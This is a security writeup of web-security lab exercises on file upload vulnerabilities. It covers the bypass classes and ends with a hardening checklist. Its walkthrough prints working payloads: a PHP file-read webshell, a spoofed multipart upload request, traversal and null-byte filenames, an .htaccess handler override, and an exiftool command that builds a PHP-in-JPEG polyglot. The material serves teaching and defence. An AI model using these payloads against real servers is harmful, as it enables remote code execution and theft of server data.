---
title: "File Upload Vulnerabilities: Filter Bypass to RCE"
description: "How weak upload validation falls to MIME spoofing, traversal, extension tricks, and polyglots, and what a hardened upload pipeline looks like."
category: "web-application"
date: 2026-02-26
tags: ["file-upload", "rce", "filter-bypass"]
featured: false
draft: false
---

A file upload is a bridge between untrusted data and the server's filesystem; built carelessly, an avatar form becomes a remote code execution primitive. The labs behind this writeup follow a familiar escalation: a server that executes anything, then stronger validation still bypassed with MIME spoofing, traversal, extension tricks, and finally a valid image carrying a PHP payload in its metadata. Each bypass targets an assumption the validator makes, and each is defeated by validating the file rather than the request.

## Overview

Upload security depends on four separate decisions:

1. **What the file is allowed to be** — extension and content type.
2. **What its actual content is** — magic bytes, image structure, embedded metadata.
3. **Where it is stored** — inside the web root or outside it.
4. **Whether it can execute** — the web server's handler configuration and file permissions.

Most bypasses exploit a validator checking only one of these. Blocking `.php` while still executing `.phtml`, or trusting the multipart `Content-Type`, does not solve the problem — it moves it.

## How it works

### Extension and MIME checks

The weakest control is a blacklist. Alternate handlers (`.phtml`, `.php5`, `.phar`), case variation, trailing characters, and double extensions slip through routinely. Trusting the client-supplied `Content-Type` is weaker still: the multipart header is attacker-controlled and can claim `image/jpeg` while the body is a script.

### Path handling

The filename is attacker input. If the server appends it to a fixed directory without normalizing, `../` escapes the upload folder into a served or executable path. Filters that strip `../` can be bypassed with encoded slashes such as `..%2f` when decoding happens afterwards.

### Null bytes and polyglots

Legacy string handling truncates at a null byte, so `exploit.php%00.jpg` passes a `.jpg` check while the filesystem stores `exploit.php`. Modern stacks have largely fixed this, but the lesson remains: validation and storage must see the same string.

A polyglot defeats content validation by being legitimate in one format and a payload in another. A valid JPEG can carry PHP in an EXIF comment; when the server executes the uploaded `.php`, the image parser is irrelevant and PHP runs the comment. The upload passes magic-byte checks because it genuinely is an image.

## Walkthrough highlights

The baseline case has no validation at all. Uploading a PHP file and requesting it back executes the code:

```php
<?php echo file_get_contents('/home/carlos/secret'); ?>
```

```http
GET /files/avatars/exploit.php HTTP/1.1
Host: LAB-ID.web-security-academy.net
```

The response contains the secret, here shown as `<REDACTED>`. This confirms the two conditions that make upload RCE possible: the file lands in a web-accessible directory and the server is configured to execute PHP there.

When the server restricts the multipart `Content-Type`, the fix is to change that header on the request. The body remains unchanged:

```http
POST /my-account/avatar HTTP/1.1
Host: LAB-ID.web-security-academy.net
Content-Type: multipart/form-data; boundary=----boundary
Cookie: session=$SESSION

------boundary
Content-Disposition: form-data; name="avatar"; filename="exploit.php"
Content-Type: image/jpeg

<?php echo file_get_contents('/home/carlos/secret'); ?>
------boundary--
```

If the upload directory does not execute PHP, the next step is to move the file somewhere that does. A plain traversal sequence is often stripped from the filename, but URL-encoding the slash can survive the filter and be decoded later:

```
filename="..%2fexploit.php"
```

The response notes that `avatars/../exploit.php` was uploaded, which means the file sits in `/files/exploit.php` — one level above the avatar directory and executable.

Extension blacklists invite two further tricks. The simplest is an alternate handler extension that the blocklist forgot, such as `.phtml`. The more powerful variant is to upload an `.htaccess` file that maps an arbitrary extension to the PHP handler:

```
AddType application/x-httpd-php .l33t
```

Once the directive is in place, `exploit.l33t` executes as PHP. This works because Apache reads `.htaccess` from the upload directory on every request; the upload itself is only a file, but the server configuration changes as a result.

Null-byte truncation follows the same pattern:

```
filename="exploit.php%00.jpg"
```

The validator sees a `.jpg` suffix, while the stored name is truncated to `exploit.php`.

For servers that verify the file really is an image, a polyglot is the answer. `ExifTool` copies the payload into the JPEG comment field while preserving the image structure:

```bash
exiftool -Comment="<?php echo 'START ' . file_get_contents('/home/carlos/secret') . ' END'; ?>" input.jpg -o polyglot.php
```

After uploading `polyglot.php` and requesting it, the response is binary image data with the secret embedded between the `START` and `END` markers, for example `<REDACTED>`. The server executed the file because of its extension, and the image checks passed because it is a real JPEG.

## Detection and prevention

- Use a strict allowlist of extensions and verify the actual file type from magic bytes and structural parsing, not from the `Content-Type` header.
- Re-encode images server-side when possible; this strips metadata, embedded payloads, and malformed chunks.
- Generate random filenames and store uploads outside the web root, serving them through a handler that sets an explicit `Content-Type` and `Content-Disposition: attachment`.
- Disable script execution in upload directories at the web-server level, and ignore `.htaccess` overrides where possible.
- Normalize and canonicalize filenames, reject path separators and null bytes, and never join user input directly into a filesystem path.
- Restrict upload directory permissions and run the web server as a low-privilege account.
- Combine file validation with antivirus scanning and size limits; treat every upload as untrusted content.

## Key takeaways

- Upload security is a pipeline problem: validation, storage location, and execution configuration must all be correct.
- Every client-supplied metadata field — filename, extension, MIME type — is attacker input.
- Blacklists always miss a handler; only a strict allowlist plus content inspection is durable.
- A file that passes an image check can still be executable, so never rely on "it looks like a JPEG" as a security decision.
